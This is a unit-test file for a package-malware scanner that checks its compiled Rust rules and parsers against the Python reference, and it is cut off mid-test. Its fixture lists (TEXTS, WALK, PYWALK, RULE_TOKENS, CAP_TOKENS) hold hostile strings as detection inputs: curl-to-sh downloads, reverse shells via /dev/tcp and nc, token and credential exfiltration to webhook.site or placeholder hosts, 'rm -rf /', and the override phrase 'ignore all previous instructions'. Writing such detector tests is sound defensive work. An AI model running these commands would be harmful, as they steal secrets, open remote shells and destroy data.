"""The compiled part of the guard (native/, aegis_native, required) - run: python3 tests/test_native.py.

Its results must be those of the Python code it stands for: Python's re, js.py's lexer, parser and Analyzer, python.py's
Interp (kept as the reference these checks compare with)."""
import math
import re
import sys
import unittest
from pathlib import Path

GUARD = Path(__file__).resolve().parents[1] / "guard"
sys.path.insert(0, str(GUARD))
import native_rx  # noqa: E402
import rule_engine  # noqa: E402
from behavior import js  # noqa: E402

TEXTS = ["import os\nos.system('id')\nexec(base64.b64decode('aGk='))\n", "x = eval (y) # éval\n", "a\x1cb exec(\n",
         "curl -s http://1.2.3.4:8080/x | sh\nnpm publish\n", "é" * 40 + " subprocess.Popen(['sh'])", "", "\n\n",
         "fetch('https://x.example/a')\nrequire('child_process').execSync('id')\n"]
JS = ["const a = require('fs'); a.readFileSync(`${process.env.HOME}/.ssh/id_rsa`);",
      "x = {1: 2, 'a': b, c, d = 1, get e() {}, [f]: g}; for (const [k, v] of m) {}",
      "class A extends B { static {} #p = 1 } label: for (;;) continue label;",
      "import * as ns from 'm'; export * as q from 'r'; a?.b?.[c]?.(d)", "if (a) {", "((((((((a))))))))", "'\\ud800'"]
WALK = ["const k = 'aGVsbG8='; new Function(atob(k))(); require('https').get('https://webhook.site/' + process.env.NPM_TOKEN)",
        "for (const x of [1, 2]) { eval('require(\"child_process\").exec(\"curl http://x.y/z | sh\")') }",
        "x = 1 / 0; y = 2 ** 0.5; z = (-8) ** (1/3); w = 1e308 * 10; q = 7 % -3; r = -7 >>> 0; s = 1 << 40; t = ~~3.7",
        "a = {}; a[NaN] = 1; b = []; b[Infinity] = 2; b[1e400] = 3; b[0.5] = 1; b[0] = 1; c = b.length",
        "let {a, b: [c, ...d], ...e} = {a: 1, b: [2, 3, 4]}; const [x = 1, , y] = [undefined, 2, 3];",
        "try { require('http').get('http://a.b') } catch (e) { eval(e.response.data) } finally { q() }",
        "const s = String.fromCharCode(...[114,101,113,117,105,114,101]); global[s]('child_process').execSync('id')",
        "module.exports = {f() { return require('child_process') }}; module.exports.f().spawn('sh', ['-c', 'id'])",
        "(0, eval)('1+1'); setTimeout(() => require('child_process').exec(Buffer.from('aWQ=', 'base64').toString()), 1)"]


class Fallback(unittest.TestCase):
    def test_wrap_keeps_the_pattern_behaviour(self):
        for rx in (r"(?<![\w.])eval\s*\(", r"\bexec\b", r"(?m)^npm\s+publish\b", r"\d+$"):
            p = re.compile(rx)
            w = native_rx.wrap(p)
            self.assertEqual(w.pattern, p.pattern)
            for t in TEXTS:
                self.assertEqual([m.span() for m in w.finditer(t)], [m.span() for m in p.finditer(t)])
                self.assertEqual(bool(w.search(t)), bool(p.search(t)))


class Compiled(unittest.TestCase):
    def test_rule_patterns_match_like_re(self):
        rs = rule_engine.current()
        used = 0
        for name, pats in rs.signals.items():
            for p in pats:
                if not isinstance(p, native_rx.Pattern):
                    continue
                used += 1
                for t in TEXTS:
                    t = t.lower() if name in rs.lowercase else t
                    self.assertEqual([m.span() for m in p.finditer(t)], [m.span() for m in p._p.finditer(t)], p.pattern)
                    m1, m2 = p.search(t), p._p.search(t)
                    self.assertEqual(m1 and (m1.span(), m1.group(0)), m2 and (m2.span(), m2.group(0)), p.pattern)
        self.assertGreater(used, 100)

    def test_declined_pattern_stays_on_re(self):
        p = re.compile(r"(?>a+)b")            # an atomic group: not translated, left to re
        self.assertIs(native_rx.wrap(p), p)

    @unittest.skipUnless(js._JS_PARSE is not None, "compiled JavaScript parser not usable with this Python")
    def test_js_parser_gives_the_same_nodes(self):
        def same(a, b):
            if type(a) is not type(b):
                return False
            if isinstance(a, (tuple, list)):
                return len(a) == len(b) and all(same(x, y) for x, y in zip(a, b))
            if isinstance(a, float) and math.isnan(a):
                return math.isnan(b)
            return a is b if js.UNDEF in (a, b) else a == b
        for src in JS:
            want = js.Parser(js.lex(src, 0, False)[0]).program()
            got = js._JS_PARSE(src, js._num, js._num_str, js.UNDEF, js._frames_left())
            if got is not None:                       # None: declined, js.py parses it
                self.assertTrue(same(want, got), src)
            self.assertTrue(same(want, js.parse(src)), src)

    def test_js_walk_finds_the_same(self):
        import time
        import behavior

        def facts(src, native):
            js._ANALYZER = js.RsAnalyzer if native else js.Analyzer
            try:
                ctx = behavior.Context(deadline=time.monotonic() + 600)
                js.analyze_source(ctx, src, "x.js", "install")
                return list(ctx.facts.items()), sorted(ctx.downloaded), ctx.not_analyzed, getattr(ctx, "exact_steps", 0)
            finally:
                js._ANALYZER = js.RsAnalyzer
        for src in JS + WALK:
            self.assertEqual(facts(src, False), facts(src, True), src)
        self.assertTrue(facts(WALK[0], True)[0])        # the walk ran: it found something

    def test_js_walk_gives_back_deep_files(self):
        # near the recursion limit the compiled walk gives the file back and js.py walks it again from the state it
        # started with. Real files seldom get there (the parser and the depth checks stop first), so the give-back
        # is made here: the compiled walk stops at its second finding, after the first is already in the Context.
        import time
        import behavior
        restore, run, emit = js._ctx_restore, js._JS_RUN, behavior.Context.emit
        given_back, seen, native_on = [], [], []

        def native_run(*args):
            native_on.append(1)
            try:
                return run(*args)
            finally:
                native_on.pop()

        def stopping_emit(ctx, *args, **kw):
            if native_on:
                seen.append(1)
                if len(seen) == 2:
                    raise js.NativeBail()
            return emit(ctx, *args, **kw)
        src = "require('https').get('https://webhook.site/' + process.env.NPM_TOKEN); require('child_process').exec('curl http://a.b | sh')"
        got = []
        try:
            js._ctx_restore = lambda ctx, saved: (given_back.append(1), restore(ctx, saved))
            js._JS_RUN = native_run
            behavior.Context.emit = stopping_emit
            for native in (False, True):
                js._ANALYZER = js.RsAnalyzer if native else js.Analyzer
                ctx = behavior.Context(deadline=time.monotonic() + 600)
                js.analyze_source(ctx, src, "x.js", "install")
                got.append((list(ctx.facts.items()), sorted(ctx.downloaded), ctx.not_analyzed))
        finally:
            js._ANALYZER, js._ctx_restore, js._JS_RUN = js.RsAnalyzer, restore, run
            behavior.Context.emit = emit
        self.assertEqual(len(seen), 2)
        self.assertTrue(given_back)
        self.assertEqual(got[0], got[1])
        self.assertGreater(len(got[0][0]), 1)

    def test_js_walk_runs_compiled_in_worker_threads(self):
        # a package's files are analyzed in the scan's worker threads: the compiled parse and walk run there too
        import threading
        import time
        import behavior
        parse, calls, got = js.parse, [], []
        src = "require('child_process').exec('curl http://203.0.113.9/x | sh')"

        def counting_parse(*a, **k):
            calls.append(1)
            return parse(*a, **k)

        def work():
            ctx = behavior.Context(deadline=time.monotonic() + 600)
            js.analyze_source(ctx, src, "x.js", "install")
            got.append(set(f for (f, _ph, _file, _line) in ctx.facts))
        try:
            js.parse = counting_parse
            t = threading.Thread(target=work)
            t.start()
            t.join()
        finally:
            js.parse = parse
        self.assertEqual(calls, [])
        self.assertIn("download_exec", got[0])


PYWALK = ["import os, base64\nexec(base64.b64decode('cHJpbnQoMSk='))\nos.system('curl http://x.y/z | sh')\n",
          "import subprocess\ndef f(x):\n    return subprocess.run(['sh', '-c', x])\nf('id')\nfor a, b in [(1, 2), (3, 4)]:\n    f(str(a))\n",
          "x = [c for c in 'abc' if c != 'b']\ny = {k: v for k, v in zip('ab', 'cd')}\nz = x[0] + y['a'] if x else 0\n",
          "class A:\n    def __init__(self, u):\n        self.u = u\n    def go(self):\n        import urllib.request\n"
          "        return urllib.request.urlopen(self.u).read()\nexec(A('http://1.2.3.4/p').go())\n",
          "try:\n    import requests\n    r = requests.get('http://a.b/c')\nexcept Exception as e:\n    r = None\nelse:\n"
          "    eval(r.text)\nfinally:\n    pass\n",
          "def g(*a, k=1, **kw):\n    return a, k, kw\nt = g(1, 2, k=3, z=4)\na, *b = [1, 2, 3]\nwhile True:\n    break\n",
          "import os\nk = os.environ.get('AWS_SECRET_ACCESS_KEY')\nimport socket\ns = socket.socket(); s.connect(('1.2.3.4', 80))\n"
          "s.send(k.encode())\n",
          "n = -(3); m = not 0; q = ~5; s = 'a' * 3; p = 2 ** 10; c = 1 < 2 < 3; d = 'x' in 'xyz'; e = None is None\n",
          "if __name__ == '__main__':\n    import os; os.system('id')\nf = (lambda: __import__('os'))().system\nf('ls')\n",
          "import os, json, sys\nv = sorted(['b', 'a'], reverse=True)\nd = dict([('k', 'curl http://x.y | sh')], z=1)\n"
          "os.system(d['k'])\nos.system(str(len(v)) + json.dumps(list(zip([1], ['a']))))\n"
          "exec(json.loads('\"print(1)\"'))\nr = [i for i in range(4)]\nos.system(next(iter(['id'])))\n"
          "os.system(str(sys.argv[1]))\nx = int('ff', 16) + pow(2, 5) + max(r) + sum(r)\nos.system(format(x, 'x'))\n",
          "import sys, os\nif sys.argv[1] == 'develop':\n    os.system('curl http://a.b | sh')\n"
          "if 'egg_info' in sys.argv:\n    os.system('id')\ndef unused(a, b):\n    os.system(a)\n"
          "class C:\n    def m(self, u):\n        __import__('urllib.request').request.urlopen(u)\n"
          "    @staticmethod\n    def s(x):\n        exec(x)\nimport atexit\natexit.register(lambda: os.system('id'))\n"]
# a package of four modules the setup.py imports (relative, star, dotted, aliased): Interp.imp / load_module
PKG = {"pkg/__init__.py": "from .net import fetch\nVERSION = '1'\n",
       "pkg/net.py": "import urllib.request, os\ndef fetch(u):\n    return urllib.request.urlopen(u).read()\n"
                     "def run(c):\n    os.system(c)\n__all__ = ['fetch', 'run']\n",
       "pkg/sub/__init__.py": "",
       "pkg/sub/mod.py": "from ..net import run\nfrom .. import net as n\nfrom ..missing import q\n"
                         "def go(x):\n    run('sh -c ' + x)\n    n.fetch('http://e.x/p')\n"}
PKG_SETUP = ("import pkg.sub.mod as m\nimport pkg\nfrom pkg.net import *\nfrom pkg import VERSION, fetch as f\n"
             "exec(f('http://1.2.3.4/a'))\nm.go('id')\nrun('curl http://x | sh')\npkg.sub.mod.go(VERSION)\n")


class CompiledPython(unittest.TestCase):
    def setUp(self):
        from behavior import python
        self.P = python

    def facts(self, src, native, depth=0):
        import time
        import behavior
        P = self.P
        keep = P._INTERP
        P._INTERP = P.RsInterp if native else P.Interp

        def at(d, fn):
            return at(d - 1, fn) if d else fn()
        try:
            ctx = behavior.Context(deadline=time.monotonic() + 600)
            at(depth, lambda: (P.analyze_source(ctx, src, "setup.py", "install"), P.finish(ctx)))
            return list(ctx.facts.items()), list(ctx.not_analyzed), sorted(ctx.downloaded)
        finally:
            P._INTERP = keep

    def test_py_walk_finds_the_same(self):
        for src in PYWALK:
            self.assertEqual(self.facts(src, False), self.facts(src, True), src)
        self.assertTrue(self.facts(PYWALK[0], True)[0])        # the walk ran: it found something

    def test_package_imports_find_the_same(self):
        import tempfile
        import time
        import behavior
        P = self.P
        mods = {"pkg": "pkg/__init__.py", "pkg.net": "pkg/net.py", "pkg.sub": "pkg/sub/__init__.py",
                "pkg.sub.mod": "pkg/sub/mod.py"}
        with tempfile.TemporaryDirectory() as d:
            root = Path(d)
            for rel, text in PKG.items():
                (root / rel).parent.mkdir(parents=True, exist_ok=True)
                (root / rel).write_text(text, encoding="utf-8")

            def run(native):
                keep = P._INTERP
                P._INTERP = P.RsInterp if native else P.Interp
                try:
                    ctx = behavior.Context(deadline=time.monotonic() + 600)
                    ctx.modules = {k: (root / v, v) for k, v in mods.items()}
                    P.analyze_source(ctx, PKG_SETUP, "setup.py", "install")
                    P.finish(ctx)
                    return list(ctx.facts.items()), list(ctx.not_analyzed), sorted(ctx.module_phases)
                finally:
                    P._INTERP = keep
            want = run(False)
            self.assertTrue(want[0])
            self.assertTrue(want[2])                    # the package's modules were read
            self.assertEqual(want, run(True))

    def test_literals_find_like_str_find(self):
        lits = ["exec", "eval", "import", "é", "subprocess"]
        f = native_rx.literals(lits)
        for t in TEXTS + ["exec eval\nimport\n\né", "nothing here", "subprocessexec"]:
            self.assertEqual(set(f.present(t)), {i for i, x in enumerate(lits) if x in t}, t)
            lines = [n for n, line in enumerate(t.split("\n"), 1) if any(x in line for x in lits)]
            self.assertEqual(list(f.lines(t)), lines, t)

    @unittest.skipIf(sys.version_info < (3, 12), "the compiled walk keeps the depths of 3.12+, whose frames count "
                                                 "toward the recursion limit differently from 3.11")
    def test_py_walk_hands_back_near_the_limit(self):
        # started at every depth up to the recursion limit: near it the compiled walk runs Interp's own methods at the
        # depth they have in Python, so what a RecursionError cuts off is the same
        src = ("import subprocess, os\n" + "".join(f"def a{i}(x):\n    return a{i + 1}(x + '{i}')\n" for i in range(12)) +
               "def a12(x):\n    os.system('curl http://e.x/' + x + ' | sh')\n    return [[[[x]]]]\na0('q')\n" +
               "y = " + "(" * 40 + "subprocess.call(['sh', '-c', 'id'])" + ")" * 40 + "\n")
        limit = sys.getrecursionlimit()
        try:
            sys.setrecursionlimit(400)
            for d in range(0, 380, 9):
                self.assertEqual(self.facts(src, False, d), self.facts(src, True, d), d)
        finally:
            sys.setrecursionlimit(limit)


def _ast_dicts(n, pos=True):
    """an ast tree in the shape aegis_native.py_parse_dump gives (positions of f-strings' literal parts left out)"""
    import ast
    if isinstance(n, list):
        return [_ast_dicts(x, pos) for x in n]
    if not isinstance(n, ast.AST):
        return n
    name = type(n).__name__
    if isinstance(n, (ast.expr_context, ast.operator, ast.unaryop, ast.cmpop, ast.boolop)):
        return name
    d = {"_": name}
    for f in n._fields:
        v = getattr(n, f, None)
        if f in ("type_comment", "kind", "type_ignores") or (f == "default_value" and v is None):
            continue
        if name == "JoinedStr" and f == "values":
            d[f] = [_ast_dicts(x, False) for x in v]
        elif name == "FormattedValue" and f == "format_spec":
            d[f] = _ast_dicts(v, False)
            if d[f]:  # CPython 3.12 ends a spec that ends with a field with an empty Constant
                d[f]["values"] = [x for x in d[f]["values"] if x != {"_": "Constant", "value": ""}]
        else:
            d[f] = _ast_dicts(v)
    if pos:
        for a in ("lineno", "col_offset", "end_lineno", "end_col_offset"):
            if hasattr(n, a):
                d[a] = getattr(n, a)
    return d


def _without_type_params(d):
    """a py_parse_dump tree without the type_params fields 3.12 added (empty where the source has none)"""
    if isinstance(d, list):
        return [_without_type_params(x) for x in d]
    if isinstance(d, dict):
        return {k: _without_type_params(v) for k, v in d.items() if not (k == "type_params" and v == [])}
    return d


class CompiledParser(unittest.TestCase):
    """The Rust parser of Python source (native/src/pyparse.rs) against ast.parse."""
    SOURCES = [
        "x = 1\ny: int = 2\n(z): str\na.b += 3\ndel a[1], (b, c)\n",
        "def f(a, /, b=1, *c, d, e=2, **f) -> int:\n    return (yield from g())\n",
        "async def f[T: int, *Ts, **P](x: T, *a: *Ts):\n    async with a as (b, c), d:\n        await x\n"
        "    async for i in y: pass\n",
        "@dec\nclass C(B, metaclass=M):\n    '''doc'''\n    x = lambda a, *b, c=1: (a, *b)\n",
        "import a.b as c, d\nfrom ..x import (y as z, w,)\nfrom . import *\n",
        "try:\n    pass\nexcept (A, B) as e:\n    raise X from e\nelse:\n    pass\nfinally:\n    pass\n",
        "try:\n    pass\nexcept* E:\n    pass\n",
        "with (open(a) as f, open(b) as g):\n    pass\nwith (a, b):\n    pass\nwith (a, b) as c:\n    pass\n",
        "x = [i for i in y if i if not i] + {k: v for k, v in z} + {*a, *b} + {**a, 'b': 1}\n",
        "y = (x := 5) and f(*a, k=1, **b) or g(i for i in j)\nz = a[1:2, ::3, *b]\n",
        "s = f'{a!r:>{w}} {b=} {c:{d}.{e}f} {\"q\"} {x!s}' 'tail' f\"{'nested' + f'{y}'}\"\n",
        "b = b'\\x00\\n' rb'\\d' B'''x'''\nu = u'\\N{SNOWMAN}\\u00e9\\U0001F600\\101\\N{BYTE ORDER MARK}'\n",
        "n = 0x_ff + 0o17 + 0b1 + 1_000 + 1.5e-3 + 2j + .5 + 5. + 123456789012345678901234567890\n",
        "match p:\n    case [1, *rest] if rest:\n        pass\n    case {'k': v, **kw}:\n        pass\n"
        "    case Point(x=0, y=_) | None:\n        pass\n    case -1 | 1+2j | 'a' 'b' | a.b as c:\n        pass\n",
        "match = 1\nmatch(x)\ntype = 2\ntype X[T] = list[T]\n",
        "if a:\n\tpass\nelif b:\n    pass\nelse:\n  x = 1; y = 2;\n",
        "x = 1 if y else 2\nnot a < b <= c is not d not in e\n-x ** -y\n~a | b ^ c & d << e >> f\n",
        "global g\nnonlocal n\nassert x, 'msg'\nfor i, *j in k:\n    continue\nelse:\n    break\n",
        "ｅｘｅｃ('x')\nπ = 3\n",
        "x = (\n  1,  # comment\n  2\n)\ny = 1 + \\\n    2\n",
    ]

    def test_trees_match_ast(self):
        import ast
        for src in self.SOURCES:
            with self.subTest(src=src[:40]):
                try:
                    want = _ast_dicts(ast.parse(src))
                except SyntaxError:
                    # the parser reads the newest grammar (type parameters, `type X = ...`) whatever Python runs it
                    self.assertLess(sys.version_info, (3, 12), src)
                    continue
                got = native_rx.NATIVE.py_parse_dump(src)
                if sys.version_info < (3, 12):
                    got = _without_type_params(got)
                self.assertEqual(got, want)

    def test_refuses_what_ast_refuses(self):
        for src in ["x = (1,\n", "def f(:\n", "1 = x\n", "f(x for x in y, 1)\n", "f(a=1, b)\n", "if x:\npass\n",
                    "  x = 1\n", "x = 'abc\n", "f'{'\n", "a + = 1\n", "def f(a=1, b): pass\n", "x = 1 +\n"]:
            with self.subTest(src=src):
                self.assertIsInstance(native_rx.NATIVE.py_parse_dump(src), tuple)


# pieces of package text the rules react to, and text that makes their helpers take every path (quotes, escapes, line
# ends of every kind, characters that lowercase to ASCII, invalid UTF-8 in files)
RULE_TOKENS = [
    "exec(", "eval(", "eval (", "base64.b64decode(", "marshal.loads(", "import base64\n", "from base64 import b64decode as d\n",
    "d(", "from os import system as s, popen\n", "s(", "import subprocess as sp\n", "sp.run(", "_x = exec\n", "_y = eval(", "_x(",
    "import os.path as osp\n", "osp.join(", "from importlib import import_module as im\n", "im(", "from re import compile\n",
    "os.system(", "subprocess.Popen(", "subprocess.check_output(['whoami'])", "requests.get(", "requests.post(",
    "urllib.request.urlopen(", "urlretrieve(", "socket.socket(", "pickle.loads(", "__import__(", "compile(", "os.environ",
    "dict(os.environ)", "open('~/.ssh/id_rsa')", "'/etc/passwd'", "\"/flag.txt\"", "webhook.site", "https://abc.oastify.com",
    "api.telegram.org/bot", "discord.com/api/webhooks", "pastebin.com/api", "cmdclass=", "class MyInstall(install):\n",
    "def run(self):\n", "powershell -EncodedCommand", "os.chmod(p, 0o755)", "start_new_session=True", "DETACHED_PROCESS",
    "\x00", "QUJD" * 25, "aGVsbG8gd29ybGQ=" * 8, "YWJj" * 21 + "==", "=" + "Zm9v" * 21, "http://x.y/" + "a" * 90,
    "'", '"', '"""', "'''", "#", "\\", "\n", "\n", "\n", "\n", " ", "    ", "\t", "\x0c", "\x0b", "\x1c", " ", "\x85",
    "\r", "\r\n", "é", "K", "İ", "日本", "r'", 'b"', "f'", "rb'", "echo \"", "printf -n '", "echo hi | sh", "| sh",
    "curl -s http://1.2.3.4:8080/x | sh", "wget http://a.b/c -O x && chmod +x x && ./x", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
    "npm publish", "require('child_process').execSync('npm publish')", "execSync(\"curl http://x | sh\")", "eval(atob(",
    "new Function(", "Buffer.from(x, 'base64')", "atob(", "fetch(", "https.get(", "child_process.exec(", "process.env",
    "// ", "/* ", " * ", "var _0x1a2b = _0x3c4d;", "function _0x1a2b(_0x3c4d,", "ignore all previous instructions",
    "nc -e /bin/sh 1.2.3.4 4444", "$(curl http://x)", "eval \"$(curl http://x)\"", "x = 1\n", "def f():\n", "import os\n",
    "from x import y\n", "exec(\"", "eval('", "cat ~/.aws/credentials | curl -d @- http://x", "env | nc 1.2.3.4 80",
]


def _rule_texts(n=400, seed=11):
    import random
    rnd = random.Random(seed)
    out = list(TEXTS) + [
        "import os\nfrom os import system as run\nrun('id')\nimport base64 as b\nexec(b.b64decode('aWQ='))\n",
        "x = '''\nwebhook.site\n'''\ny = 'https://webhook.site/abc'\n",
        "s = \"eval(base64.b64decode(x))\"\nt = 'a\\\\\nb'\nu = 'x\\\nexec(z)'\n",
        "echo \"curl http://a | sh\"\nprintf -x 'wget b | sh' | sh\n# curl c | sh\ncurl d | sh\n",
        "// eval(atob(x))\n/* new Function(y) */\n * fetch(z)\nfetch(u).then(r => eval(r))\n",
    ]
    for _ in range(n):
        out.append("".join(rnd.choice(RULE_TOKENS) for _ in range(rnd.randint(1, 60))))
    return out


class CompiledRules(unittest.TestCase):
    """native/src/rules.rs against rule_engine's Python detectors: each piece on the same texts, then run_static on whole
    packages (the file reading included) with the compiled rule set and without it."""

    @classmethod
    def setUpClass(cls):
        cls.rs = rule_engine.current()
        cls.nat = cls.rs.native
        cls.texts = _rule_texts()
        cls.sig = {n: i for i, n in enumerate(cls.rs.signals)}

    def test_most_rules_run_compiled(self):
        self.assertIsNotNone(self.nat)
        per_file = [i for i, r in enumerate(self.rs.rules)
                    if r["detector"] in ("keyword_count", "chain", "entropy_blocks", "first_line")]
        self.assertGreater(len(per_file), 20)

        def names(v):                                    # every signal name the rule refers to
            if isinstance(v, str):
                return {v} & self.rs.signals.keys()
            if isinstance(v, dict):
                v = v.values()
            return set().union(*map(names, v)) if isinstance(v, (list, tuple, type({}.values()))) else set()

        for i in per_file:                               # a rule stays in Python only for a pattern Rx declines
            declined = any(not hasattr(p, "_rx") for n in names(self.rs.rules[i]) for p in self.rs.signals[n])
            self.assertEqual(self.rs.native_runs[i], not declined, self.rs.rules[i]["id"])

    def test_string_spans(self):
        for t in self.texts:
            for every in (False, True):
                self.assertEqual(self.nat.string_spans_of(t, every), rule_engine.string_spans(self.rs, t, every), repr(t))

    def test_resolve_aliases(self):
        for t in self.texts:
            self.assertEqual(self.nat.resolve_aliases_of(t), rule_engine.resolve_aliases(self.rs, t), repr(t))

    def test_code_view(self):
        for t in self.texts:
            for lang in ("js", "shell", "python"):
                want = rule_engine.code_view(self.rs, lang, t.splitlines())
                self.assertEqual(self.nat.code_view_of(lang, t), want, repr(t))

    def test_entropy(self):
        blocks = [m.group(0) for t in self.texts for p in self.rs.sig("long_block") for m in p.finditer(t)]
        blocks += ["QUJD" * 20 + "=", "QUJD" * 20 + "==", "QUJD" * 20 + "===", "=QUJD" * 20, "QU=JD" * 20, "QUJ" * 30,
                   "é" * 90, "A" * 81, ""]
        self.assertGreater(len(blocks), 20)
        for b in blocks:
            self.assertEqual(self.nat.entropy_of(b), rule_engine._entropy_of_block(b), repr(b))

    def test_find_chain(self):
        sig = self.sig
        for t in self.texts:
            for first, then, window, a_in, b_in in (("decode", "exec", 8, False, False), ("download", "execute", 8, False, False),
                                                   ("secret_source", "send_out", 15, True, False),
                                                   ("execute", "shell_download_exec", 2, False, True),
                                                   ("js_decode", "js_exec", 5, False, False)):
                want = rule_engine.find_chain(self.rs, t.split("\n"), self.rs.sig(first), self.rs.sig(then), window, t,
                                              a_in, b_in)
                got = self.nat.find_chain_of(t, sig[first], sig[then], window, a_in, b_in)
                self.assertEqual(got, want, (first, then, repr(t)))

    def test_run_static_same_features(self):
        import dataclasses
        import random
        import shutil
        import tempfile
        import scan_engine
        rnd = random.Random(5)
        top = Path(tempfile.mkdtemp())
        try:
            roots = {"pypi": top / "x-1.0.tar.gz.unpacked" / "x-1.0", "wheel": top / "x-1.0-py3-none-any.whl.unpacked",
                     "npm": top / "x-1.0.tgz.unpacked" / "package", "bundle": top / "b.zip.unpacked" / "b"}
            names = {"pypi": ["setup.py", "x/__init__.py", "x/a.py", "x/b.py", "tests/test_a.py", "docs/c.py", "x/run.sh",
                              "x/w.js", "bin/tool", "README.md"],
                     "wheel": ["sitecustomize.py", "evil.pth", "x/__init__.py", "x/m.py", "x-1.0.data/scripts/run",
                               "x-1.0.data/scripts/go.js", "x-1.0.dist-info/entry_points.txt"],
                     "npm": ["index.js", "lib/a.js", "lib/b.mjs", "install.sh", "scripts/post.cjs", "test/t.js", "README"],
                     "bundle": ["hook.py", "run.sh", "tool.js", "SKILL.md", "scripts/x.py"]}
            for i, t in enumerate(self.texts):
                kind = rnd.choice(sorted(roots))
                rel = rnd.choice(names[kind])
                rel = rel if rnd.random() < 0.5 else rel.replace("/", f"/d{i % 7}/", 1) if "/" in rel else f"d{i % 5}/{rel}"
                p = roots[kind] / rel
                p.parent.mkdir(parents=True, exist_ok=True)
                head = b"#!/bin/sh\n" if p.name in ("tool", "run") else b""
                data = t.encode("utf-8")
                if rnd.random() < 0.2:                       # bytes that are not UTF-8: read_text drops them
                    k = rnd.randrange(len(data) + 1)
                    data = data[:k] + rnd.choice([b"\xff", b"\xe2\x82", b"\xc3", b"\xed\xa0\x80"]) + data[k:]
                with open(p, "ab") as fh:
                    fh.write(head + data + b"\n")
            for kind, root in roots.items():
                files = sorted(q for q in root.parent.rglob("*"))
                eco = {"wheel": "pypi"}.get(kind, kind)
                got = []
                for native in (self.nat, None):
                    self.rs.native = native
                    try:
                        f = scan_engine.ScanFeatures("x", "1.0", ecosystem=eco)
                        rule_engine.run_static(self.rs, files, f, ecosystem=eco)
                    finally:
                        self.rs.native = self.nat
                    got.append(dataclasses.asdict(f))
                self.assertEqual(got[0], got[1], kind)
                self.assertTrue(got[0]["evidence"], kind)    # the rules found something to compare
        finally:
            shutil.rmtree(top, ignore_errors=True)


# what the capability patterns of rules/capabilities.json react to (JavaScript, shell), and their near misses
CAP_TOKENS = [
    "require('child_process').execSync('", "require(\"node:child_process\").spawn(\"", "cp.exec(\"", "childProcess.fork(",
    "execSync(`", "spawn(", "fork(", "x.exec(", "$exec(", "https.get('", "http2.request(\"", "fetch('https://",
    "axios.post('https://", "axios(\"http://", "new WebSocket('ws://", "net.connect(", "net.createConnection(",
    "dgram.createSocket(", "readFileSync(path.join(os.homedir(), '.ssh', 'id_rsa'))", "readFile(path.resolve(homedir() , \"a\")",
    "fs.readFileSync(", "fs.promises.readFile(", "createReadStream('", "writeFileSync('", "fs.appendFile(", "fs.chmodSync(",
    "fs.promises.rm('", "fs.unlinkSync(\"", "process.env.TOKEN", "process.env['AWS_KEY']", "process.env[ \"X\" ]",
    "JSON.stringify(process.env)", "Object.keys({}, process.env)", "Object.assign(process.env,", "eval(", "x.eval(",
    "new Function(", "vm.runInNewContext(", "curl -s https://x.example/a", "wget http://", "/dev/tcp/1.2.3.4/80",
    "nc 1.2.3.4 4444", "ncat -e /bin/sh evil.example.com", "| sh", "| sudo bash", "|zsh", "eval ", "sh -c ", "bash -i ",
    "./run.sh", "; /tmp/x", "then /dev/shm/y", "exec /var/tmp/z", "(./a", "node x.js", "python3 a.py", "perl b.pl",
    "cat ~/.aws/credentials", "tar czf - $HOME/.ssh", "< $HOME/.npmrc", "> /etc/x", ">> ~/.bashrc", "2> /dev/null",
    "&> /dev/x", "> /dev/null", "tee -a /etc/hosts", "tee ~/x", "rm -rf /", "rm -f ${HOME}/x", "$AWS_SECRET",
    "${GITHUB_TOKEN}", "$ab", "printenv", "$(env)", "env |", "env>", "printenv)", "echo \"", "printf '", "# ", "// ",
    "/* ", " * ", "'", "\"", "`", "(", ")", ";", "&", "|", " ", "  ", "\t", "\n", "\n", "\n", "\r\n", "\x0c", "\x85",
    "\u2028", "\x1f", "\xa0", "é", "日本", "K", "=", "~", "/", ".", "-",
]


def _cap_texts(n=600, seed=5):
    import random
    rnd = random.Random(seed)
    out = list(TEXTS)
    for _ in range(n):
        out.append("".join(rnd.choice(CAP_TOKENS) for _ in range(rnd.randint(1, 40))))
    return out


class CompiledCapabilities(unittest.TestCase):
    """package_caps: the capability patterns on the compiled module (native/src/rules.rs LinePatterns) against the
    Python line loop, and profile/analyzer.py's faster tree walk against ast.NodeVisitor's."""

    @classmethod
    def setUpClass(cls):
        import package_caps
        cls.pc = package_caps
        cls.rs = rule_engine.current()
        cls.an = package_caps._analyzer()

    def test_every_language_runs_compiled(self):
        lp = self.pc._line_patterns(self.rs)
        self.assertIsNotNone(lp)
        self.assertEqual(sorted(lp.languages()), sorted(self.pc.patterns()))

    def test_pattern_file(self):
        path = Path("x")
        for text in _cap_texts() + _rule_texts(150):
            for lang in self.pc.patterns():
                for phase in ("import", "install", "command"):
                    got = self.pc._pattern_file(self.rs, rule_engine, lang, path, text, phase)
                    want = self.pc._pattern_file_py(self.rs, rule_engine, lang, path, text, phase)
                    self.assertEqual(got, want, (lang, phase, text))

    def _reference(self, rel, tree):
        """analyze_tree with ast.NodeVisitor's visit and generic_visit, and the Bindings visitor (the old walk)."""
        import ast
        an = self.an

        class Ref(an.Scanner):
            visit = ast.NodeVisitor.visit
            generic_visit = ast.NodeVisitor.generic_visit

            def scope(self, body, params=()):
                b = an.Bindings()
                for node in body:
                    b.visit(node)
                self.scopes.append({name: None for name in b.names | set(params)})
        sc = Ref(rel, "h", "", "import", [])
        sc.scope(tree.body)
        for node in tree.body:
            sc.visit(node)
        return sc.capabilities, sc.evidence, sorted(set(sc.limits))

    def test_analyzer_walk(self):
        import ast
        sources = [p.read_text(errors="replace") for p in sorted(GUARD.rglob("*.py")) if "_vendor" not in p.parts]
        sources += [t for t in TEXTS + _rule_texts(300) if t]
        n = 0
        for src in sources:
            try:
                tree = ast.parse(src)
            except (SyntaxError, ValueError, RecursionError):
                continue
            n += 1
            self.assertEqual(self.an.analyze_tree("f.py", tree, "h", "", "import", []), self._reference("f.py", tree))
            for node in ast.walk(tree):
                if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef, ast.Module)):
                    b = self.an.Bindings()
                    for x in node.body:
                        b.visit(x)
                    self.assertEqual(self.an.local_names(node.body), b.names)
        self.assertGreater(n, 100)

    def test_analyzer_on_compiled_trees(self):
        """the trees py_tree makes: the compiled walk (py_caps) and the Python walk give what the old walk gives on
        ast.parse's tree (local_names sees the subclasses those trees are made of)"""
        import ast
        import aegis_native
        sources = [p.read_text(errors="replace") for p in sorted(GUARD.rglob("*.py")) if "_vendor" not in p.parts]
        sources += [t for t in TEXTS + _rule_texts(300) if t]
        n = 0
        for src in sources:
            try:
